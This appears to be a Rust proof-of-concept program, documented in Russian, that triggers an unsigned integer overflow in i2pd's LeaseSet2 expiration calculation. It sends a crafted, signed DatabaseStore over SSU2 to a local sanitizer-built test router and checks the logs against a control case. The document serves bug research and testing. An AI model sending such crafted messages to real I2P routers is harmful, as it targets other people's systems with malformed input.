//! POC: `LeaseSet2` с `published + expires >= 2^32` — переполнение
//! `uint32_t` в `LeaseSet2::ReadFromBuffer` (`LeaseSet.cpp:338`).
//!
//! ## Баг
//!
//! ```text
//! SetExpirationTime ((m_PublishedTimestamp + expires)*1000LL);
//! ```
//!
//! `m_PublishedTimestamp` — `uint32_t`, `expires` — `uint16_t`, поэтому
//! сумма выполняется в `unsigned int` и **заворачивается по модулю 2^32**
//! (это не UB языка, но `uu_build.au.sh` собирает i2pd с
//! `-fsanitize=unsigned-integer-overflow`, и такой вход даёт
//! `runtime error: unsigned integer overflow`). Множитель `1000LL`
//! применяется уже к завернувшемуся значению. Тот же расчёт есть в
//! `ReadFromBufferEncrypted` (`LeaseSet.cpp:514`), то есть через
//! encrypted LS2 (store type 5) он тоже достижим.
//!
//! Последствия: `published = 0xFFFFFFFF`, `expires = 0xFFFF` дают
//! `(0xFFFFFFFF + 0xFFFF) mod 2^32 = 0xFFFE`, то есть срок жизни
//! `65_534_000` мс — 2 января 1970. Честный `u64`-расчёт дал бы
//! `4_295_032_830_000` мс (2106 год). При этом `published` из будущего
//! сам по себе проверкой не отсекается: `LeaseSet2` сравнивает только
//! `GetExpirationTime() > now + 12 мин` (`LeaseSet.cpp:460`), а
//! завернувшееся значение в прошлом — проверку проходит.
//!
//! ## Что делает POC
//!
//! 1. Подключается к стенду i2pd по SSU2 и объявляет свой loopback-адрес
//!    (published `SSU2v4`), как остальные POC'и.
//! 2. Шлёт **прямой** `DatabaseStore` (type 3) с `LeaseSet2`, у которого
//!    `published = 0xFFFFFFFF`, `expires = 0xFFFF`; всё остальное валидно
//!    (подпись, одна lease, `end_date` в пределах 10 минут).
//! 3. Читает хвост лога стенда и печатает строки `runtime error` /
//!    `LeaseSet2` — там должен быть отчёт `UBSan` со стеком до
//!    `LeaseSet2::ReadFromBuffer`.
//! 4. Спрашивает `DatabaseLookup` (type `LeaseSet`) по тому же ключу:
//!    i2pd завернувшийся LS2 не хранит (`IsExpired` → «Unpublished or
//!    expired or future `LeaseSet2` received»), поэтому в ответе будет
//!    `DatabaseSearchReply`, а не `DatabaseStore`.
//! 5. Контрольный опыт: тот же LS2 с нормальными `published`/`expires`
//!    (`now`, `600` с) — его i2pd обязан сохранить и отдать в
//!    `DatabaseStore` на такой же lookup. Без контроля «не сохранил»
//!    нельзя отличить от «стенд не флудфилл и вообще не разбирал
//!    store».
//!
//! ## Требования к стенду
//!
//! Стенд обязан быть **флудфиллом**: `NetDb::HandleDatabaseStoreMsg`
//! отбрасывает `LeaseSet`-store от нефлудфилла ещё до разбора
//! («Not Floodfill, `LeaseSet` store request ignored», `NetDb.cpp:879-884`),
//! и тогда POC ничего не проверит. Кроме того, `DatabaseStore` должен
//! прийти **напрямую** (не из туннеля): LS-store с `msg->from != nullptr`
//! i2pd молча пропускает (`NetDb.cpp:885`), а прямой I2NP по SSU2
//! приходит с `from == nullptr`. Запуск:
//!
//! ```text
//! UU_I2P_FLOODFILL=1 ./run-ssu2.sh 2>&1 | tee /tmp/opencode/i2pd-ssu2.log
//! UU_I2P_LIVE_RI=~/.local/opt/i2pd-uu/datadir/router.info \
//! UU_I2P_LIVE_SSU2=127.0.0.1:12345 \
//!     cargo run --example uu-i2p-poc-i2pd-lease-set2-timestamp-wrap
//! ```
//!
//! ## Статус
//!
//! - i2pd `3.0.0-295-gc483ec40` + `i2pd_build_asan_ubsan_*`:
//!     - в логе `runtime error: unsigned integer overflow: 4294967295 +
//!       65535 cannot be represented in type 'uint32_t'`, стек ведёт в
//!       `LeaseSet2::ReadFromBuffer` (через `NetDb::AddLeaseSet2`);
//!       санитайзер восстанавливается (обработчик не
//!       `-fno-sanitize-recover`), стенд жив;
//!     - LS2 не сохраняется («Unpublished or expired or future
//!       `LeaseSet2` received»), lookup возвращает `DatabaseSearchReply`;
//!       контрольный LS2 при этом сохраняется и отдаётся в
//!       `DatabaseStore`;
//!     - clang'овский `UBSan` печатает отчёт **один раз на адрес
//!       исходника за процесс** (проверено на отдельной программе:
//!       второй вызов `(a + b)` в том же процессе молчит), поэтому
//!       повторный прогон POC на том же стенде строки `runtime error`
//!       не даст — для чистого отчёта стенд перезапускают. На сам факт
//!       усечения указывает `Unpublished or expired or future
//!       LeaseSet2 received`;
//! - наш `LeaseSet2::from_buffer` такой вход отвергает с
//!   `I2PError::NumericRange` (`AGENTS.md`, «Числовые конверсии»:
//!   заворот `published + expires` — это усечение, а не нормальный
//!   диапазон).

use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use tokio::net::UdpSocket;
use tokio::time::{Instant, sleep, timeout};
use tracing::{info, warn};
use tracing_subscriber::{EnvFilter, fmt};

use uu_i2p::{
    I2PTag, IdentHash,
    config::{DEFAULT_NET_ID, DEFAULT_VERSION},
    crypto::I2PX25519Keys,
    database_lookup::DatabaseLookup,
    database_search_reply::DatabaseSearchReply,
    database_store::DatabaseStore,
    i2np::I2npMessageType,
    i2np_message::I2npMessage,
    lease::Lease,
    lease_set2::LeaseSet2,
    private_keys::I2PPrivateKeys,
    router_info::{FullRouterInfo, RouterInfo, RouterInfoCaps},
    router_info_address::I2PAddress,
    ssu2_pool::{Ssu2Event, Ssu2Local, Ssu2Pool},
};

/// Время жизни lease контрольного LS2, секунды.
///
/// i2pd отвергает LS2, истекающий позже `now + 12 минут`
/// (`LEASESET_EXPIRATION_TIME_THRESHOLD`, `LeaseSet.h:68`), поэтому 10
/// минут — с запасом.
const LEASE_TTL_SECS: u64 = 600;

/// `published` завернувшегося LS2: максимум `u32`.
const WRAPPED_PUBLISHED: u32 = u32::MAX;

/// `expires` завернувшегося LS2: максимум `u16` (сумма точно > 2^32).
const WRAPPED_EXPIRES: u16 = u16::MAX;

/// Лог стенда: его хвост POC читает сам, чтобы показать отчёт `UBSan`.
const DEFAULT_LOG: &str = "/tmp/opencode/i2pd-ssu2.log";

fn now_ms() -> u64 {
    u64::try_from(
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("system clock before epoch")
            .as_millis(),
    )
    .expect("milliseconds since epoch exceed u64")
}

fn now_secs() -> u32 {
    u32::try_from(now_ms() / 1000).unwrap_or(u32::MAX)
}

fn init_tracing() {
    let _ = fmt()
        .with_env_filter(EnvFilter::from_default_env())
        .try_init();
}

struct Args {
    ri_path: String,
    addr_override: Option<SocketAddr>,
    log_path: String,
}

fn parse_args() -> Args {
    let ri_path = std::env::args()
        .nth(1)
        .or_else(|| std::env::var("UU_I2P_LIVE_RI").ok());
    let Some(ri_path) = ri_path else {
        eprintln!(
            "usage: uu-i2p-poc-i2pd-lease-set2-timestamp-wrap <router.info> [host:port]\n\
             \n\
             (или UU_I2P_LIVE_RI=/path/to/router.info, UU_I2P_LIVE_SSU2=host:port,\n\
              UU_I2P_LIVE_LOG=/path/to/log)"
        );
        std::process::exit(1);
    };
    let addr_override = std::env::args()
        .nth(2)
        .or_else(|| std::env::var("UU_I2P_LIVE_SSU2").ok())
        .map(|s| s.parse::<SocketAddr>().expect("host:port"));
    let log_path = std::env::var("UU_I2P_LIVE_LOG").unwrap_or_else(|_| DEFAULT_LOG.to_owned());
    Args {
        ri_path,
        addr_override,
        log_path,
    }
}

/// Ждёт `Established`, попутно логируя прочие события.
async fn wait_established(pool: &Ssu2Pool) -> IdentHash {
    let deadline = Instant::now() + Duration::from_secs(20);
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        match timeout(remaining, pool.next_event())
            .await
            .expect("timeout waiting for Established")
            .expect("pool event")
        {
            Ssu2Event::Established { ident, .. } => return ident,
            Ssu2Event::Disconnected { ident } => panic!("disconnected from {}", ident.to_base64()),
            other => info!(?other, "event (before Established)"),
        }
    }
}

/// Наш `RouterInfo` — обычный роутер с published SSU2v4-адресом на loopback.
///
/// Loopback обязателен: i2pd рвёт `SessionConfirmed`, если опубликованный
/// хост не равен адресу, с которого пришла сессия
/// (`SSU2Session.cpp:1400`), а сессия идёт через 127.0.0.1. Loopback
/// считается допустимым published-хостом только потому, что в конфиге
/// стенда `reservedrange = false`.
///
/// # Errors
///
/// Ошибки генерации ключей, сборки/сериализации `RouterInfo`, разбора
/// его в [`Ssu2Local::new`].
fn build_local(
    port: u16,
    static_keys: I2PX25519Keys,
    intro_key: [u8; 32],
) -> uu_i2p::error::Result<(Ssu2Local, I2PPrivateKeys)> {
    let keys = I2PPrivateKeys::generate_default()?;
    let address = I2PAddress::ssu2_published(
        IpAddr::V4(Ipv4Addr::LOCALHOST),
        port,
        I2PTag::from_array(*static_keys.public_key()),
        I2PTag::from_array(intro_key),
    );
    let body = RouterInfo::builder()
        .timestamp(now_ms())
        .add_address(address)
        .caps(RouterInfoCaps::default())
        .version(DEFAULT_VERSION)
        .net_id(i32::from(DEFAULT_NET_ID))
        .build();
    let ri_bytes = FullRouterInfo::from_keys(&keys, body)?.to_buffer()?;
    let local = Ssu2Local::new(static_keys, intro_key, ri_bytes, DEFAULT_NET_ID, false)?;
    Ok((local, keys))
}

/// Один `LeaseSet2`, который POC кладёт в `DatabaseStore`.
struct TestLeaseSet {
    ident: IdentHash,
    /// Время истечения так, как его посчитает i2pd: сумма
    /// `published + expires` в `u32` (с заворотом), умножить на 1000.
    i2pd_expiration_ms: u64,
    /// Время истечения при честном `u64`-расчёте — для сравнения.
    exact_expiration_ms: u64,
    bytes: Vec<u8>,
}

/// Собирает подписанный `LeaseSet2` с заданными `published`/`expires`.
///
/// # Errors
///
/// Ошибки генерации ключей и сериализации LS2.
fn build_test_lease_set(
    keys: &I2PPrivateKeys,
    gateway: IdentHash,
    published: u32,
    expires: u16,
) -> uu_i2p::error::Result<TestLeaseSet> {
    let ls = LeaseSet2::builder()
        .published_timestamp(published)
        .expires(expires)
        .add_lease(Lease::new(
            gateway,
            rand::random::<u32>() | 1,
            (u64::from(now_secs()) + LEASE_TTL_SECS) * 1000,
        ))
        .build(keys)?;
    let wrapped = published.wrapping_add(u32::from(expires));
    Ok(TestLeaseSet {
        ident: *ls.ident_hash(),
        i2pd_expiration_ms: u64::from(wrapped) * 1000,
        exact_expiration_ms: (u64::from(published) + u64::from(expires)) * 1000,
        bytes: ls.to_buffer()?,
    })
}

/// Хвост лога, начиная с `offset`: только строки, которые относятся к
/// проверке (UBSan-отчёт, разбор LS2, путь store).
fn log_tail(path: &str, offset: u64) -> Vec<String> {
    let Ok(data) = std::fs::read(path) else {
        return Vec::new();
    };
    let start = usize::try_from(offset)
        .ok()
        .filter(|start| *start <= data.len())
        .unwrap_or(0);
    String::from_utf8_lossy(&data[start..])
        .lines()
        .filter(|line| {
            line.contains("runtime error")
                || line.contains("LeaseSet2")
                || line.contains("LeaseSet")
                || line.contains("Not Floodfill")
                || line.contains("Database store")
                || line.contains("UBSan")
                || line.contains("SUMMARY")
        })
        .map(str::to_owned)
        .collect()
}

fn log_len(path: &str) -> u64 {
    std::fs::metadata(path).map_or(0, |m| m.len())
}

/// Что i2pd ответил на `DatabaseLookup`.
#[derive(Debug)]
enum LookupReply {
    /// `DatabaseStore` с `LeaseSet` — объект сохранён и отдан.
    Stored(Vec<u8>),
    /// `DatabaseSearchReply` — объекта нет (или нас послали к другим).
    NotFound(DatabaseSearchReply),
    /// Ответа не дождались.
    Timeout,
}

/// Посылает `DatabaseLookup` и ждёт ответ по тому же ключу.
///
/// # Errors
///
/// Ошибки отправки сообщения в пул.
async fn lookup(
    pool: &Ssu2Pool,
    peer: &IdentHash,
    key: IdentHash,
    our_ident: IdentHash,
) -> uu_i2p::error::Result<LookupReply> {
    let lookup = DatabaseLookup::new_lease_set(key, our_ident, None, vec![]);
    let message = I2npMessage::new(I2npMessageType::DatabaseLookup, lookup.to_buffer()?);
    pool.send_to(peer, message).await?;

    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let remaining = deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() {
            return Ok(LookupReply::Timeout);
        }
        let Ok(Ok(event)) = timeout(remaining, pool.next_event()).await else {
            return Ok(LookupReply::Timeout);
        };
        let Ssu2Event::Message { message, .. } = event else {
            continue;
        };
        match message.message_type() {
            I2npMessageType::DatabaseStore => {
                let store = DatabaseStore::from_buffer(message.payload())?;
                if store.key == key {
                    return Ok(LookupReply::Stored(store.payload_raw().to_vec()));
                }
            }
            I2npMessageType::DatabaseSearchReply => {
                let reply = DatabaseSearchReply::from_buffer(message.payload())?;
                if reply.key == key {
                    return Ok(LookupReply::NotFound(reply));
                }
            }
            _ => {}
        }
    }
}

/// Подключается к стенду и готовит оба LS2: завернувшийся и контрольный.
async fn prepare(args: &Args) -> (Ssu2Pool, IdentHash, IdentHash, TestLeaseSet, TestLeaseSet) {
    let ri_bytes = std::fs::read(&args.ri_path).expect("read RouterInfo");
    let remote_ri = FullRouterInfo::from_buffer(&ri_bytes).expect("parse RouterInfo");
    let i2pd = *remote_ri.ident_hash();

    let socket = UdpSocket::bind("127.0.0.1:0").await.expect("bind udp");
    let local_addr = socket.local_addr().expect("local_addr");
    let static_keys = I2PX25519Keys::generate();
    let intro: [u8; 32] = rand::random();
    let (local, our_keys) =
        build_local(local_addr.port(), static_keys, intro).expect("build our RouterInfo");
    let ours = *our_keys.public().ident_hash();
    let pool = Ssu2Pool::with_socket(socket, local).expect("Ssu2Pool");

    let ls_keys = I2PPrivateKeys::generate_default().expect("generate LS keys");
    let wrapped = build_test_lease_set(&ls_keys, ours, WRAPPED_PUBLISHED, WRAPPED_EXPIRES)
        .expect("build wrapped LeaseSet2");
    let control = build_test_lease_set(
        &ls_keys,
        ours,
        now_secs(),
        u16::try_from(LEASE_TTL_SECS).expect("TTL влезает в u16"),
    )
    .expect("control");

    println!();
    println!("Наш роутер:        {}", ours.to_base64());
    println!("Наш SSU2:          {local_addr}");
    println!();
    println!("--- Завернувшийся LeaseSet2 ---");
    println!("published:         {WRAPPED_PUBLISHED} (0xFFFFFFFF)");
    println!("expires:           {WRAPPED_EXPIRES} (0xFFFF)");
    println!(
        "сумма в u32:       {} (переполнение {})",
        WRAPPED_PUBLISHED.wrapping_add(u32::from(WRAPPED_EXPIRES)),
        u64::from(WRAPPED_PUBLISHED) + u64::from(WRAPPED_EXPIRES) - u64::from(u32::MAX) - 1
    );
    println!(
        "expiration у i2pd: {} мс (1970)",
        wrapped.i2pd_expiration_ms
    );
    println!("наш парсер:        NumericRange (published + expires не влезает в u32)");
    println!(
        "честный u64:       {} мс (2106; i2pd такой LS2 не хранит: срок 1970)",
        wrapped.exact_expiration_ms
    );
    println!(
        "ключ LS2:          {} ({} байт)",
        wrapped.ident.to_base32(),
        wrapped.bytes.len()
    );
    println!("флаги LS2:         0x0000 (обычный публичный LS2)");

    let ident = timeout(Duration::from_secs(20), async {
        match args.addr_override {
            Some(addr) => pool.connect_to(&ri_bytes, addr).await,
            None => pool.connect(&ri_bytes).await,
        }
    })
    .await
    .expect("connect timeout")
    .expect("connect failed");
    assert_eq!(ident, i2pd, "connected to a different router");
    let _ = wait_established(&pool).await;
    println!("SSU2: соединение с i2pd установлено");

    (pool, i2pd, ours, wrapped, control)
}

/// Шлёт `DatabaseStore` с LS2 и печатает новый хвост лога стенда.
async fn store_lease_set(
    pool: &Ssu2Pool,
    peer: &IdentHash,
    ls: &TestLeaseSet,
    log_path: &str,
    label: &str,
) {
    let offset = log_len(log_path);
    let store = DatabaseStore::new_lease_set2(ls.ident, ls.bytes.clone());
    pool.send_to(
        peer,
        I2npMessage::new(
            I2npMessageType::DatabaseStore,
            store.to_buffer().expect("store"),
        ),
    )
    .await
    .expect("send store");
    println!("DatabaseStore ({label}) отправлен, ждём разбора…");
    sleep(Duration::from_secs(2)).await;

    let lines = log_tail(log_path, offset);
    if lines.is_empty() {
        warn!(
            "в логе {log_path} нет новых строк — стенд не флудфилл (UU_I2P_FLOODFILL=1) \
             или лог пишется в другой файл (UU_I2P_LIVE_LOG)"
        );
    } else {
        println!("--- новый хвост лога i2pd ---");
        for line in &lines {
            println!("  {line}");
        }
        if !lines.iter().any(|line| line.contains("runtime error")) {
            println!(
                "  (отчёта UBSan нет: clang печатает его один раз на адрес исходника \
                 за процесс — перезапустите стенд, чтобы увидеть снова)"
            );
        }
    }
}

#[tokio::main]
async fn main() {
    init_tracing();
    let args = parse_args();
    println!("=== POC: i2pd LeaseSet2, published + expires переполняет u32 ===");
    println!("RouterInfo i2pd: {}", args.ri_path);
    println!("Лог i2pd:        {}", args.log_path);

    let (pool, i2pd, ours, wrapped, control) = prepare(&args).await;

    // --- 1. Завернувшийся LS2: i2pd должен разобрать и упереться в UBSan.
    store_lease_set(&pool, &i2pd, &wrapped, &args.log_path, "завернувшийся LS2").await;
    match lookup(&pool, &i2pd, wrapped.ident, ours)
        .await
        .expect("lookup wrapped")
    {
        LookupReply::Stored(bytes) => println!(
            "lookup завернувшегося LS2: ОТДАН ({} байт) — i2pd его сохранил?!",
            bytes.len()
        ),
        LookupReply::NotFound(reply) => println!(
            "lookup завернувшегося LS2: не найден (search reply, {} хешей)",
            reply.peer_hashes.len()
        ),
        LookupReply::Timeout => println!("lookup завернувшегося LS2: ответа нет"),
    }

    // --- 2. Контроль: тот же LS2 с нормальными полями.
    store_lease_set(&pool, &i2pd, &control, &args.log_path, "контрольный LS2").await;
    match lookup(&pool, &i2pd, control.ident, ours)
        .await
        .expect("lookup control")
    {
        LookupReply::Stored(bytes) => println!(
            "lookup контрольного LS2: ОТДАН ({} байт) — путь store рабочий",
            bytes.len()
        ),
        LookupReply::NotFound(reply) => println!(
            "lookup контрольного LS2: не найден ({} хешей) — стенд не флудфилл?",
            reply.peer_hashes.len()
        ),
        LookupReply::Timeout => println!("lookup контрольного LS2: ответа нет"),
    }

    let _ = pool.close(&i2pd).await;
    print_expectations();
}

/// Что должно быть в логе стенда, если POC сработал.
fn print_expectations() {
    println!();
    println!("=== Что должно быть в логе i2pd ===");
    println!("LeaseSet2:  ... unsigned integer overflow: 4294967295 + 65535 ...");
    println!("  #0 i2p::data::LeaseSet2::ReadFromBuffer libi2pd/LeaseSet.cpp:338");
    println!("NetDb: Unpublished or expired or future LeaseSet2 received: <b32>");
    println!("NetDb: Requested LeaseSet not found for <b32>   <-- завернувшийся");
    println!("NetDb: Requested LeaseSet <b32> found            <-- контрольный");
    println!();
    println!("grep -a \"runtime error\\|LeaseSet2\\|Not Floodfill\" {DEFAULT_LOG} | tail -30");
}
